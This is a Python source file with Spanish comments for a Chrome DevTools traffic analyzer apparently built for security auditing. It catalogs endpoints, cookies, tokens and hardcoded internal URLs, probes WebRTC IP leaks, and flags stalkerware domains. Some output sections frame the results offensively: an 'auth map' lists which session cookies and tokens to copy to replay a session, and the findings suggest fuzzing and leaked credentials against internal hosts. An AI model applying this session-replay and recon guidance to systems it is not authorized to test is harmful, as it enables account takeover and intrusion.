"""
ARGOS v3 — Analizador de tráfico CDP con contexto de seguridad
Detecta credenciales expuestas, misconfiguraciones y datos sensibles.
Diferencia lo que es TUYO de lo que es DEL OBJETIVO.

Uso: python argos_ideal.py [url_opcional]
GUI:  python argos_ideal_gui.py

v3.1 (2026-06-23): integración con argos_devtools.py
  --devtools        Extracción completa: cookies, storage, DOM, JS globals,
                    fuentes, event listeners, screenshot, code coverage
  --deobfuscate     Deofusca todos los scripts JS descargados
  --hook-eval       Hookea eval() para capturar código generado dinámicamente
  --mobile iphone|android|ipad   Emula dispositivo móvil
"""

import json, sys, time, os, re, hashlib, subprocess, urllib.request, threading, socket, shutil
import sqlite3, tempfile, base64, ctypes
try:
    import ctypes.wintypes as _wintypes
    _HAS_WINTYPES = True
except (ImportError, AttributeError):
    _HAS_WINTYPES = False
import urllib.error
import websocket as ws_module
from pathlib import Path
from datetime import datetime
from urllib.parse import urlparse, parse_qs, quote as _urlquote

import argos_repeater   # motor Repeater/Decoder/M&R (stdlib, sin dependencias)

# ── Módulo DevTools Expert (2026-06-23) ──
try:
    from argos_devtools import (
        CDPSession as _DT_Session,
        extract_full as _dt_extract_full,
        hook_eval   as _dt_hook_eval,
        read_eval_captures as _dt_read_eval,
        deobfuscate_file as _dt_deobf_file,
        emulate_mobile as _dt_emulate_mobile,
    )
    _DEVTOOLS_AVAILABLE = True
except ImportError:
    _DEVTOOLS_AVAILABLE = False

# ── Reconfigurar stdout/stderr para no crashear con Unicode en Windows ──
# cp1252 (Windows console) no puede codificar emojis como 🔒.
# Con errors='replace', los caracteres problemáticos se sustituyen por � en vez de crashear.
for _stream_name in ('stdout', 'stderr'):
    _stream = getattr(sys, _stream_name, None)
    if _stream is not None and hasattr(_stream, 'reconfigure'):
        try:
            _stream.reconfigure(encoding='utf-8', errors='replace')
        except Exception:
            # Si reconfigure falla (ej: stream cerrado), no pasa nada
            pass

ARGOS_DIR  = Path(__file__).resolve().parent
OUTPUT_DIR = ARGOS_DIR / "output"
CDP_PORT   = 9222
CHROME_PATH = r"C:\Program Files\Google\Chrome\Application\chrome.exe"
CHROME_USER = str(ARGOS_DIR / "chrome-profile")
CHROME_USER_CLEAN = str(ARGOS_DIR / "chrome-profile-clean")

# ════════════════════════════════════════════════════════════════
# ╔═══════════════════════════════════════════════════════════════╗
# ║  ⚠️  PARTE CRÍTICA 1: Separación propias vs expuestas       ║
# ║  ──────────────────────────────────────────────────────────── ║
# ║  Por qué importa:                                            ║
# ║  Si escaneas tráfico y ves "password: hola123", no sabes si  ║
# ║  es TU contraseña o la del sitio que estás auditando. Un     ║
# ║  atacante diferencia: "esto es mío (ruido)" vs "esto puedo  ║
# ║  usarlo contra alguien". Sin esta distinción, todo hallazgo   ║
# ║  es inservible — estás viendo tu propio reflejo.             ║
# ║                                                               ║
# ║  Qué pasa sin esto: Reportas tu propia sesión como hallazgo. ║
# ║  Das score 10 a TU cookie. Parece que encontraste algo       ║
# ║  grave cuando solo estás viendo tu propio login.              ║
# ║                                                               ║
# ║  De dónde sacan estos datos los atacantes:                   ║
# ║  - XSS en sitios vulnerables roba cookies de VÍCTIMA          ║
# ║  - MitM en WiFi público intercepta sesiones ajenas             ║
# ║  - Malware lee cookies/session storage del navegador          ║
# ║  - Phishing captura creds que la VÍCTIMA introduce            ║
# ╚═══════════════════════════════════════════════════════════════╝
# ════════════════════════════════════════════════════════════════

# Dominios considerados "propios" — tráfico hacia aquí es TU sesión,
# no datos expuestos del objetivo.
OWN_DOMAINS = {
    "accounts.google.com", "login.microsoftonline.com",
    "auth0.com", "login.yahoo.com",
    "appleid.apple.com", "signin.aws.amazon.com",
}

# Dominios de ruido — métricas, CDNs, fuentes, etc.
NOISE_DOMAINS = {
    "google-analytics.com", "googletagmanager.com", "doubleclick.net",
    "facebook.net", "analytics.twitter.com", "hotjar.com",
    "segment.io", "amplitude.com", "mixpanel.com",
    "cloudflareinsights.com", "newrelic.com", "sentry.io",
    "cdn.jsdelivr.net", "unpkg.com", "cdnjs.cloudflare.com",
}

# ── Dominios de stalkerware (apps de vigilancia comercial) ──
# Si ARGOS captura tráfico hacia estos dominios → alerta CRITICO
_STALKERWARE_DOMAINS = {
    "mspy.com", "dashboard.mspy.com", "app.mspy.com", "a.mspy.com",
    "d.mspy.com", "cdn.mspy.com",
    "flexispy.com", "flexispy.server",
    "umobix.com", "hoverwatch.com", "cocospy.com", "xnspy.com",
    "spyzie.com", "thetruthspy.com", "mobilespy.com", "spyera.com",
    "clevguard.com", "eyzy.com",
    "highstermobile.com", "autoforward.com", "easyspy.com",
    "phonespector.com", "spyic.com", "spyine.com", "neatspy.com",
    "clickfree.com", "minspy.com", "spytrack.com", "fami360.net",
    "pc tattletale.com", "retinax.com",
    "cerberapp.com", "theonespy.com", "ownspy.com",
}

NOISE_EXT = {
    ".css", ".png", ".jpg", ".jpeg", ".gif", ".svg",
    ".woff", ".woff2", ".ttf", ".eot", ".ico", ".webp",
    ".mp4", ".mp3", ".webm", ".pdf", ".zip", ".gz",
    # .map QUITADO (v3.2): los source maps de producción exponen el código
    # fuente original (comentarios, endpoints internos) — hay que escanearlos.
}

# ════════ INVENTARIOS ESTRUCTURADOS (v3.2) ════════
# Antes: el motor solo escaneaba texto y "ya". Ahora además se cataloga lo
# estructural de la sesión, que es lo que sirve para recon/escalado:
#   _API_ENDPOINTS  → todos los endpoints contactados (método + conteo)
#   _GRAPHQL_OPS    → operaciones GraphQL con persistedQuery hash (replayable)
#   _HDR_MATRIX     → qué cabeceras manda/acepta cada dominio
#   _THIRD_PARTIES  → con quién habla el objetivo (adtech, analytics, CDN)
#   _HTTP_ERRORS    → 4xx/5xx catalogados (los bodies de error antes NO se
#                     descargaban: solo se leía body si status == 200)
# Estado de módulo: save_all() los vuelca a ficheros al final de la sesión.
_API_ENDPOINTS = {}
_GRAPHQL_OPS   = {}
_HDR_MATRIX    = {}
_THIRD_PARTIES = {}
_HTTP_ERRORS   = []
_ERR_BODY_FETCHED = [0]   # nº de bodies de error ya en cola (cota anti-inundación)
_REQ_COOKIES   = {}   # {dom: {cookie_name: count}} — cookies que la API RECIBE (v3.2)

def _inv_reset():
    _API_ENDPOINTS.clear(); _GRAPHQL_OPS.clear(); _HDR_MATRIX.clear()
    _THIRD_PARTIES.clear(); _HTTP_ERRORS.clear(); _ERR_BODY_FETCHED[0] = 0
    _REQ_COOKIES.clear(); _JS_URLS.clear(); _JS_URLS_INT.clear()
    _JS_URLS_REPORTED.clear(); _COOKIE_LIFETIME.clear()

def _inv_record_request(url, headers, post_data, target_domain):
    """Endpoints + terceros + cabeceras de petición + inventario GraphQL."""
    try:
        p = urlparse(url)
        dom = p.netloc.lower()
        if not dom:
            return
        path = p.path or "/"
        ep = _API_ENDPOINTS.setdefault(f"{dom}{path}", {"method": "POST" if post_data else "GET", "count": 0})
        ep["count"] += 1
        is_first = bool(target_domain) and (target_domain.lower() in dom)
        _THIRD_PARTIES.setdefault(dom, {"count": 0, "first": is_first})["count"] += 1
        m = _HDR_MATRIX.setdefault(dom, {"req": {}, "resp": {}})
        for h in (headers or {}):
            m["req"][h] = m["req"].get(h, 0) + 1
        # v3.2 — nombres de cookies que la API RECIBE (cabecera Cookie de la petición).
        # Esto es el mapa de replay: dice exactamente qué cookie copiar para cada dominio.
        for h, v in (headers or {}).items():
            if h.lower() == "cookie" and v:
                rc = _REQ_COOKIES.setdefault(dom, {})
                for pair in v.split(";"):
                    if "=" in pair:
                        rc[pair.split("=", 1)[0].strip()] = rc.get(pair.split("=", 1)[0].strip(), 0) + 1
        if post_data and ("graphql" in path.lower() or "graphql" in post_data[:300].lower()):
            try:
                _j = json.loads(post_data)
            except Exception:
                _j = None
            ops = _j if isinstance(_j, list) else ([_j] if isinstance(_j, dict) else [])
            for o in ops:
                if not isinstance(o, dict):
                    continue
                name = o.get("operationName") or "(anónima)"
                pq   = (o.get("extensions") or {}).get("persistedQuery") or {}
                sha  = pq.get("sha256Hash", "")
                vars_ = ", ".join(sorted((o.get("variables") or {}).keys()))
                sig = f"{dom}|{name}|{sha}"
                g = _GRAPHQL_OPS.setdefault(sig, {"url": f"{dom}{path}", "operation": name,
                                                  "sha256": sha, "variables": vars_, "count": 0})
                g["count"] += 1
    except Exception:
        pass

def _inv_record_response(url, headers, status, content_type, target_domain):
    """Cabeceras de respuesta por dominio + catálogo de errores 4xx/5xx."""
    try:
        p = urlparse(url)
        dom = p.netloc.lower()
        if not dom:
            return
        m = _HDR_MATRIX.setdefault(dom, {"req": {}, "resp": {}})
        for h in (headers or {}):
            m["resp"][h] = m["resp"].get(h, 0) + 1
        is_first = bool(target_domain) and (target_domain.lower() in dom)
        _THIRD_PARTIES.setdefault(dom, {"count": 0, "first": is_first})["count"] += 1
        if 400 <= status < 600:
            _HTTP_ERRORS.append({"url": url[:200], "status": status, "ct": (content_type or "")[:60]})
            if len(_HTTP_ERRORS) > 2000:
                del _HTTP_ERRORS[:1000]   # cota: sesión torrencial de errores no crece sin techo
    except Exception:
        pass

# ════════ SONDA DE ENTORNO DE PÁGINA (v3.2 — sección C) ════════
# Datos del entorno que el tráfico no muestra y que NADIE pedía antes:
#   permisos concedidos al objetivo (geolocalización, cámara...), service
#   workers registrados, iframes cross-origin y leak WebRTC/STUN.
_PAGE_ENV = {}

# JS de la sonda: una sola IIFE async, returnByValue. STUN de Google como
# servidor público (UDP, va FUERA del proxy HTTP — por eso el srflx revela la
# IP pública real aunque haya proxy, que es justo el leak que interesa).
_PAGE_ENV_JS = """
(async () => {
  const out = {permissions: [], service_workers: [], iframes: [], webrtc: null};
  const _names = ['geolocation', 'camera', 'microphone', 'notifications', 'clipboard-read', 'persistent-storage'];
  for (const n of _names) {
    try {
      const st = await navigator.permissions.query({name: n});
      out.permissions.push({name: n, state: st.state});
    } catch (e) { out.permissions.push({name: n, state: 'unsupported'}); }
  }
  try {
    const regs = await navigator.serviceWorker.getRegistrations();
    out.service_workers = regs.map(r => ({
      scope: r.scope,
      script: ((r.active || r.installing || r.waiting) || {}).scriptURL || ''
    }));
  } catch (e) {}
  try {
    out.iframes = [...document.querySelectorAll('iframe')].map(f => {
      let cross = false;
      try { void f.contentWindow.location.origin; } catch (e) { cross = true; }
      return {src: (f.src || '').slice(0, 200), cross_origin: cross};
    });
  } catch (e) {}
  try {
    out.webrtc = await new Promise((resolve) => {
      const found = {};
      try {
        const pc = new RTCPeerConnection({iceServers: [{urls: 'stun:stun.l.google.com:19302'}]});
        pc.createDataChannel('x');
        pc.onicecandidate = (e) => {
          if (!e.candidate) { try { pc.close(); } catch (err) {} return resolve(Object.values(found)); }
          const c = e.candidate.candidate || '';
          const m = /(\\d+\\.\\d+\\.\\d+\\.\\d+)/.exec(c);
          if (m) {
            if (c.indexOf('typ srflx') >= 0 || c.indexOf('typ prflx') >= 0) found.srflx = m[1];
            else if (c.indexOf('typ host') >= 0 && !found.host) found.host = m[1];
          }
        };
        pc.createOffer().then(o => pc.setLocalDescription(o)).catch(() => {});
        setTimeout(() => { try { pc.close(); } catch (err) {} resolve(Object.values(found)); }, 3000);
      } catch (e) { resolve([]); }
    });
  } catch (e) { out.webrtc = null; }
  return JSON.stringify(out);
})()
"""

def _probe_page_env(ws, base_id=9900):
    """Ejecuta _PAGE_ENV_JS en la página activa y devuelve el dict. Sin tocar
    nada: solo lecturas (permissions.query, getRegistrations, DOM, STUN)."""
    try:
        ws.send(json.dumps({
            "id": base_id,
            "method": "Runtime.evaluate",
            "params": {"expression": _PAGE_ENV_JS, "awaitPromise": True, "returnByValue": True},
        }))
        deadline = time.time() + 10
        while time.time() < deadline:
            try:
                ws.settimeout(0.5)
                msg = json.loads(ws.recv())
                if msg.get("id") == base_id:
                    res = msg.get("result", {}).get("result", {})
                    if res.get("type") == "string":
                        return json.loads(res.get("value", "{}"))
                    return {"_error": res.get("description", "respuesta no-string")}
            except ws_module.WebSocketTimeoutException:
                continue
            except Exception as e:
                return {"_error": str(e)}
        return {"_error": "timeout 10s"}
    except Exception as e:
        return {"_error": str(e)}

# v3.2 — Contadores de APIs sensibles leídos del shim al final de la sesión.
# {clave "api|detail": {"api","detail","count","first","last"}} — tal cual devuelve
# window.__ARGOS_API_CALLS. Solo vive aquí (memoria de la sesión) + api_calls.txt.
_API_CALLS = {}

def _read_api_calls(ws, msg_id=9950):
    """Lee window.__ARGOS_API_CALLS de la página activa (poblado por _API_SHIM_JS
    durante TODA la sesión). Lectura pura: JSON.stringify del mapa."""
    try:
        ws.send(json.dumps({
            "id": msg_id,
            "method": "Runtime.evaluate",
            "params": {"expression": "JSON.stringify(window.__ARGOS_API_CALLS||{})", "returnByValue": True},
        }))
        deadline = time.time() + 6
        while time.time() < deadline:
            try:
                ws.settimeout(0.5)
                msg = json.loads(ws.recv())
                if msg.get("id") == msg_id:
                    res = msg.get("result", {}).get("result", {})
                    if res.get("type") == "string":
                        return json.loads(res.get("value", "{}"))
                    return {}
            except ws_module.WebSocketTimeoutException:
                continue
            except Exception:
                return {}
        return {}
    except Exception:
        return {}

# v3.2 — Vida de las cookies de sesión vistas en Set-Cookie (Expires/Max-Age).
# Métrica de peligro: cuánto dura una sesión robada. {dom: {nombre: {...}}}
_COOKIE_LIFETIME = {}

def _record_cookie_lifetime(url, set_cookie_val):
    """Extrae nombre + Expires/Max-Age de UNA cabecera Set-Cookie y lo cataloga."""
    dom = urlparse(url).hostname or "?"
    parts = [p.strip() for p in set_cookie_val.split(";")]
    if not parts or "=" not in parts[0]:
        return
    name = parts[0].split("=", 1)[0].strip()
    max_age = expires = None
    for p in parts[1:]:
        _l = p.lower()
        if _l.startswith("max-age="):
            try:
                max_age = int(p.split("=", 1)[1])
            except Exception:
                pass
        elif _l.startswith("expires="):
            expires = p.split("=", 1)[1].strip()
    entry = _COOKIE_LIFETIME.setdefault(dom, {})
    cur = entry.get(name)
    if cur and cur.get("days", -1) >= 0:
        return  # ya catalogada con valor válido — no pisar
    days = None
    if max_age is not None:
        days = max_age / 86400.0
    elif expires:
        try:
            from email.utils import parsedate_to_datetime
            dt = parsedate_to_datetime(expires)
            days = (dt.timestamp() - time.time()) / 86400.0
        except Exception:
            days = None
    entry[name] = {
        "days": round(days, 1) if days is not None else None,
        "expires": expires,
        "max_age": max_age,
        "sesion": days is None,   # cookie de sesión: muere al cerrar el navegador
    }

def _add_cookie_lifetimes(fh):
    """Sección cookie_lifetimes dentro de generate_inventories."""
    fh.write(f"ARGOS — VIDA DE LAS COOKIES DE SESION  ({datetime.now().strftime('%Y-%m-%d %H:%M')})\n")
    fh.write("=" * 70 + "\n")
    fh.write("Cuánto vive una sesión robada si alguien copia la cookie.\n\n")
    if not _COOKIE_LIFETIME:
        fh.write("  Ninguna Set-Cookie con vida declarada.\n")
        return
    for dom in sorted(_COOKIE_LIFETIME):
        fh.write(f"{dom}\n" + "-" * 60 + "\n")
        for name, d in sorted(_COOKIE_LIFETIME[dom].items(), key=lambda kv: -(kv[1].get("days") or 0)):
            if d.get("days") is not None:
                tag = " ⚠ PERSISTENTE >1 AÑO" if d["days"] > 365 else (" ⚠ larga" if d["days"] > 30 else "")
                fh.write(f"  {name:<28} vive {d['days']:.0f} días (Max-Age/Expires){tag}\n")
            else:
                fh.write(f"  {name:<28} cookie de SESIÓN (muere al cerrar el navegador)\n")
        fh.write("\n")

# ── v3.2 — URLs hardcodeadas en bodies (JS sobre todo) ──
# Lo que el bundle JS del site menciona por su cuenta: backends internos,
# staging, buckets cloud, webhooks. Dominios que el tráfico del proxy NO
# habría mostrado si esa URL solo vive en código no ejecutado.
_JS_URLS = {}         # {dom: {"count": N, "samples": [max 5]}}
_JS_URLS_INT = []     # URLs "interesantes" (staging/admin/cloud/webhook) — cap 300
_JS_URLS_REPORTED = set()  # ya convertidas en hallazgo (evita duplicar en re-saves)
_JS_URL_RE = re.compile(r"""https?://[^\s"'<>\\`)\]]{4,200}""")
_JS_URL_INT_KW = ("staging", "admin", "internal", "internal-api", "uat", "preprod",
                  "dev.", "test.", "s3.amazonaws", "s3-", "storage.googleapis",
                  "blob.core.windows", "firebaseio", "supabase.co", "herokuapp",
                  "vercel.app", "netlify.app", "ngrok", "webhook", "execute-api",
                  "api-gateway", "amazonaws")

def _record_js_urls(base_url, body, content_type):
    """Cataloga URLs hardcodeadas de un body (JS/bundles). Caps declarados:
    2MB por body, 300 URLs interesantes por sesión, 5 muestras por dominio."""
    try:
        if not body or len(body) > 2_000_000:
            return
        ct = (content_type or "").lower()
        if any(ct.startswith(p) for p in ("image/", "video/", "audio/", "font/")):
            return
        base_host = (urlparse(base_url).hostname or "").lower()
        seen = set()
        for u_txt in _JS_URL_RE.findall(body):
            if u_txt in seen:
                continue
            seen.add(u_txt)
            try:
                u = urlparse(u_txt)
                host = u.hostname
            except Exception:
                continue
            if not host or host == base_host or host.endswith("." + base_host):
                continue
            d = _JS_URLS.setdefault(host, {"count": 0, "samples": []})
            d["count"] += 1
            if len(d["samples"]) < 5:
                d["samples"].append(u_txt[:160])
            low = u_txt.lower()
            if (any(k in low for k in _JS_URL_INT_KW) and len(_JS_URLS_INT) < 300
                    and u_txt not in _JS_URLS_INT):
                _JS_URLS_INT.append(u_txt)
    except Exception:
        pass

def generate_js_urls(findings, session_dir=None, target_label=None):
    """js_urls.txt + hallazgo por URL interesante (staging/admin/buckets)."""
    if session_dir is None:
        session_dir = OUTPUT_DIR
    for path in [OUTPUT_DIR, session_dir]:
        with open(path / "js_urls.txt", "w", encoding="utf-8") as fh:
            fh.write(f"ARGOS — URLs HARDCODEADAS EN EL JS DEL OBJETIVO  ({datetime.now().strftime('%Y-%m-%d %H:%M')})\n")
            fh.write("=" * 70 + "\n")
            fh.write("Dominios mencionados en el código del site (incluye código no ejecutado:\n")
            fh.write("backends alternativos, staging, buckets — oro de recon).\n\n")
            if not _JS_URLS:
                fh.write("  Ninguna (o bodies JS no capturados).\n")
            for dom in sorted(_JS_URLS, key=lambda d: -_JS_URLS[d]["count"]):
                fh.write(f"  x{_JS_URLS[dom]['count']:<6} {dom}\n")
                for s in _JS_URLS[dom]["samples"]:
                    fh.write(f"         {s}\n")
            fh.write("\nINTERESANTES (recon: staging/admin/cloud/webhooks)\n" + "-" * 60 + "\n")
            if not _JS_URLS_INT:
                fh.write("  Ninguna.\n")
            for u in _JS_URLS_INT:
                fh.write(f"  {u}\n")
    # Hallazgos de URLs interesantes — dedup por re-saves (solo 1 vez por valor)
    for u in _JS_URLS_INT:
        if u in _JS_URLS_REPORTED:
            continue
        _JS_URLS_REPORTED.add(u)
        low = u.lower()
        _kw = next((k for k in _JS_URL_INT_KW if k in low), "")
        findings.append({
            "type":      "URL interna en JS del objetivo",
            "score":     6,
            "severity":  "medium",
            "ownership": "exposed",
            "value":     u,
            "value_display": u[:120],
            "source":    "js_urls",
            "url":       target_label or "",
            "url_display": target_label or "",
            "timestamp": datetime.now().strftime("%H:%M:%S"),
            "explain":   f"El JS del objetivo menciona '{_kw}' en {u} — endpoint/entorno no visible en el tráfico normal: probar acceso directo, fuzzing de rutas y credenciales filtradas para ese host.",
        })

def generate_auth_map(findings, session_dir=None, target_label=None):
    """auth_map.txt — CÓMO se autentica el objetivo y cómo se reproduce la sesión:
    cookies que la API recibe (Cookie header), cookies que emite (Set-Cookie),
    tokens JWT/Bearer vistos y endpoints por dominio."""
    if session_dir is None:
        session_dir = OUTPUT_DIR
    # Tokens desde findings
    jwts = []      # [{dom, alg, life, window, preview}]
    bearers = {}   # {dom: count}
    for f in findings:
        t = (f.get("type", "") or "").lower()
        val = f.get("value", "") or ""
        dom = (urlparse(f.get("url", "")).hostname or f.get("url_display", "") or "?").lower()
        if t == "jwt en respuesta" or (val.startswith("eyJ") and val.count(".") == 2):
            jwts.append({"dom": dom, "alg": f.get("jwt_alg", "?"),
                         "life": f.get("jwt_session_life", ""), "window": f.get("jwt_window", ""),
                         "preview": val[:40] + "…"})
        elif "bearer" in t:
            bearers[dom] = bearers.get(dom, 0) + 1
    jwts = jwts[:20]   # cap 20 JWT — suficientes para el mapa
    doms = sorted(set(_REQ_COOKIES) | set(_COOKIE_LIFETIME) | {j["dom"] for j in jwts} | set(bearers))
    for path in [OUTPUT_DIR, session_dir]:
        with open(path / "auth_map.txt", "w", encoding="utf-8") as fh:
            fh.write(f"ARGOS — MAPA DE AUTENTICACIÓN  ({datetime.now().strftime('%Y-%m-%d %H:%M')})\n")
            fh.write("=" * 70 + "\n")
            fh.write("Cómo se autentica cada dominio y cómo se reproduce la sesión.\n\n")
            if not doms:
                fh.write("  Sin credenciales catalogadas esta sesión.\n")
                continue
            for dom in doms:
                if not dom or dom == "?":
                    continue
                fh.write(f"{dom}\n" + "-" * 60 + "\n")
                rc = _REQ_COOKIES.get(dom, {})
                cl = _COOKIE_LIFETIME.get(dom, {})
                if rc:
                    fh.write("  Cookies que la API RECIBE (vistas en 'Cookie:'):\n")
                    for n, c in sorted(rc.items(), key=lambda kv: -kv[1])[:12]:
                        life = cl.get(n, {})
                        vida = f" — vive {life['days']:.0f}d" if life.get("days") is not None else ""
                        fh.write(f"    {n}  ×{c}{vida}\n")
                elif cl:
                    fh.write("  Cookies EMITIDAS por el servidor (Set-Cookie):\n")
                    for n, d in list(cl.items())[:12]:
                        if d.get("days") is not None:
                            fh.write(f"    {n} — vive {d['days']:.0f}d\n")
                        else:
                            fh.write(f"    {n} — cookie de sesión\n")
                else:
                    fh.write("  Sin cookies catalogadas.\n")
                _dom_jwts = [j for j in jwts if dom in j["dom"] or j["dom"] in dom]
                for j in _dom_jwts[:3]:
                    fh.write(f"  JWT ({j['alg']})  vida {j['life'] or '?'}  [{j['preview']}]\n")
                    if j["window"]:
                        fh.write(f"         → {j['window']}\n")
                if dom in bearers:
                    fh.write(f"  Bearer tokens enviados ×{bearers[dom]}\n")
                _eps = [(k, v["method"], v["count"]) for k, v in _API_ENDPOINTS.items()
                        if k.startswith(dom)][:15]
                if _eps:
                    fh.write("  Endpoints principales (top 15):\n")
                    for k, met, n in _eps:
                        fh.write(f"    {met:<4} x{n:<6} {k}\n")
                if rc or _dom_jwts or dom in bearers:
                    _nombres = ", ".join(list(rc.keys())[:10])
                    _replay = f"Copiar cookies [{_nombres}]"
                    if _dom_jwts or dom in bearers:
                        _replay += " + Authorization Bearer si el endpoint lo pide"
                    fh.write(f"  REPLAY: {_replay} del dominio {dom}.\n")
                fh.write("\n")

# Snapshot de las carpetas de sesión que existían ANTES de esta captura.
# Los guardados periódicos (cada 30s) crean carpeta nueva → la "carpeta
# anterior" no sirve. El diff correcto es contra la última carpeta de una
# captura distinta, capturado aquí al arrancar run_argos.
_SESSION_DIRS_BEFORE = []

def generate_session_diff(session_dir):
    """session_diff.txt — compara los inventarios de esta sesión con la última
    captura ANTERIOR a esta (endpoints nuevos/caídos, terceros nuevos). Solo se
    llama en la primera guardada (no en re-saves de DevTools ni snapshots)."""
    try:
        _prev = None
        if _SESSION_DIRS_BEFORE:
            _prev = OUTPUT_DIR / "sessions" / sorted(_SESSION_DIRS_BEFORE)[-1]
        if _prev is None or _prev.resolve() == Path(session_dir).resolve():
            return  # primera captura que hace ARGOS: no hay con qué comparar
        _cur_ep, _prev_ep = {}, {}
        _cur_3p, _prev_3p = {}, {}
        try:
            _f = Path(session_dir) / "api_endpoints.csv"
            for ln in _f.read_text(encoding="utf-8").splitlines()[1:]:
                _p = ln.split(",", 2)
                if len(_p) == 3:
                    _cur_ep[_p[2]] = int(_p[1] or 0)
        except Exception:
            pass
        try:
            _f = _prev / "api_endpoints.csv"
            for ln in _f.read_text(encoding="utf-8").splitlines()[1:]:
                _p = ln.split(",", 2)
                if len(_p) == 3:
                    _prev_ep[_p[2]] = int(_p[1] or 0)
        except Exception:
            pass
        try:
            _f = Path(session_dir) / "third_parties.csv"
            for ln in _f.read_text(encoding="utf-8").splitlines()[1:]:
                _p = ln.split(",", 2)
                if len(_p) == 3:
                    _cur_3p[_p[2]] = int(_p[0] or 0)
        except Exception:
            pass
        try:
            _f = _prev / "third_parties.csv"
            for ln in _f.read_text(encoding="utf-8").splitlines()[1:]:
                _p = ln.split(",", 2)
                if len(_p) == 3:
                    _prev_3p[_p[2]] = int(_p[0] or 0)
        except Exception:
            pass
        _nuevos = [e for e in _cur_ep if e not in _prev_ep]
        _caidos = [e for e in _prev_ep if e not in _cur_ep]
        _3p_nuevos = [d for d in _cur_3p if d not in _prev_3p]
        with open(Path(session_dir) / "session_diff.txt", "w", encoding="utf-8") as fh:
            fh.write(f"ARGOS — DIFF CON LA SESIÓN ANTERIOR  ({datetime.now().strftime('%Y-%m-%d %H:%M')})\n")
            fh.write("=" * 70 + "\n")
            fh.write(f"Sesión previa: {_prev.name}\n")
            fh.write("(nota: si entre ambas navegaste otro objetivo, el diff mezcla targets — léelo con eso en mente)\n\n")
            fh.write(f"ENDPOINTS NUEVOS ({len(_nuevos)}):\n" + "-" * 60 + "\n")
            if not _nuevos:
                fh.write("  Ninguno.\n")
            for e in sorted(_nuevos)[:80]:
                fh.write(f"  + {e}  ×{_cur_ep[e]}\n")
            fh.write(f"\nENDPOINTS QUE DESAPARECIERON ({len(_caidos)}):\n" + "-" * 60 + "\n")
            if not _caidos:
                fh.write("  Ninguno.\n")
            for e in sorted(_caidos)[:80]:
                fh.write(f"  - {e}\n")
            fh.write(f"\nTERCEROS NUEVOS ({len(_3p_nuevos)}):\n" + "-" * 60 + "\n")
            if not _3p_nuevos:
                fh.write("  Ninguno.\n")
            for d in sorted(_3p_nuevos)[:40]:
                fh.write(f"  + {d}\n")
    except Exception:
        pass

# APIs cuyo USO del objetivo es hallazgo en sí (lo demás queda en el txt)
_API_FINDING_MAP = {
    "geolocation.getCurrentPosition": (8, "high", "El objetivo PIDE TU POSICIÓN EN VIVO",
        "Cada llamada entrega latitud/longitud exactas al site. La cadencia (cada cuántos s) dice si es tracking continuo o bajo demanda."),
    "geolocation.watchPosition": (9, "critical", "TRACKING CONTINUO de tu posición",
        "watchPosition = el site recibe un flujo constante de coordenadas sin pedir de nuevo. Es vigilancia en vivo, no un check puntual."),
    "clipboard.readText": (7, "high", "El objetivo LEE TU PORTAPAPELES",
        "Todo lo que copies mientras la pestaña está abierta (contraseñas de gestor, links con tokens, notas) le llega en texto plano."),
    "clipboard.read": (7, "high", "El objetivo LEE TU PORTAPAPELES",
        "Todo lo que copies mientras la pestaña está abierta le llega (imágenes incluidas en esta API)."),
    "getUserMedia": (6, "medium", "El objetivo solicita CÁMARA/MIC",
        "Con permiso concedido, la llamada activa el sensor sin diálogo. El detalle dice si pidió audio, vídeo o ambos."),
    "Notification.requestPermission": (4, "low", "El objetivo pide permiso de NOTIFICACIONES",
        "Vía de re-engagement y de push persistente tras cerrar la pestaña."),
}

def generate_api_calls(session_dir=None):
    """Vuelca los contadores de APIs a api_calls.txt (+ JSON crudo)."""
    if session_dir is None:
        session_dir = OUTPUT_DIR
    if not _API_CALLS:
        return
    for path in [OUTPUT_DIR, session_dir]:
        try:
            (path / "api_calls.json").write_text(json.dumps(_API_CALLS, indent=2), encoding="utf-8")
        except Exception:
            pass
        with open(path / "api_calls.txt", "w", encoding="utf-8") as fh:
            fh.write(f"ARGOS — USO DE APIs SENSIBLES POR EL OBJETIVO  ({datetime.now().strftime('%Y-%m-%d %H:%M')})\n")
            fh.write("=" * 70 + "\n")
            fh.write("Lo que la página EJECUTÓ durante la sesión (shim inyectado), no lo que declara.\n\n")
            _sens = {k: v for k, v in _API_CALLS.items() if not k.startswith(("fetch|", "xhr"))}
            if _sens:
                fh.write("APIS SENSIBLES USADAS\n" + "-" * 60 + "\n")
                for k, v in sorted(_sens.items(), key=lambda kv: -kv[1].get("count", 0)):
                    fh.write(f"  {v.get('api','?'):<34} x{v.get('count',0):<6}")
                    if v.get("detail"):
                        fh.write(f" ({v['detail']})")
                    fh.write("\n")
            else:
                fh.write("APIS SENSIBLES USADAS\n" + "-" * 60 + "\n  Ninguna durante la sesión.\n")
            _reqs = {k: v for k, v in _API_CALLS.items() if k.startswith(("fetch|", "xhr"))}
            if _reqs:
                fh.write("\nTOP ENDPOINTS DEL JS PROPIO DEL SITE (fetch/XHR)\n" + "-" * 60 + "\n")
                _top = sorted(_reqs.items(), key=lambda kv: -kv[1].get("count", 0))[:40]
                for k, v in _top:
                    fh.write(f"  x{v.get('count',0):<7} {v.get('detail','?')}\n")
                _resto = len(_reqs) - len(_top)
                if _resto > 0:
                    fh.write(f"  ... (+{_resto} endpoints más — cap 40, total en api_calls.json)\n")

def _probe_api_calls(ws, add_finding, target_url):
    """Lee los contadores del shim y convierte en hallazgos los usos sensibles.
    Cadencia: (last-first)/count → 'cada Xs' aprox."""
    _data = _read_api_calls(ws)
    if not _data:
        print(f"  {Y}[APIS] Sin contadores (shim no activo en esta página){X}")
        return
    _API_CALLS.clear()
    _API_CALLS.update(_data)
    _n = 0
    for k, v in _data.items():
        api = v.get("api", "")
        if api not in _API_FINDING_MAP:
            continue
        _score, _sev, _label, _why = _API_FINDING_MAP[api]
        count = v.get("count", 0)
        # cadencia solo si hay >1 llamada separadas en el tiempo
        cad = ""
        try:
            span = (v.get("last", 0) - v.get("first", 0)) / 1000.0
            if count > 1 and span > 0:
                cad = f" — {count} llamadas en {span:.0f}s (~cada {span/max(count-1,1):.0f}s)"
            elif count > 1:
                cad = f" — {count} llamadas seguidas"
        except Exception:
            pass
        add_finding({
            "type":      _label,
            "score":     _score,
            "severity":  _sev,
            "ownership": "own",
            "value":     f"{api} x{count}{(' | ' + v['detail']) if v.get('detail') else ''}",
            "value_display": f"{api} × {count} durante la sesión{cad}",
            "source":    "api_shim",
            "url":       target_url or "",
            "url_display": (target_url or "")[:100],
            "timestamp": datetime.now().strftime("%H:%M:%S"),
            "explain":   _why + cad,
        })
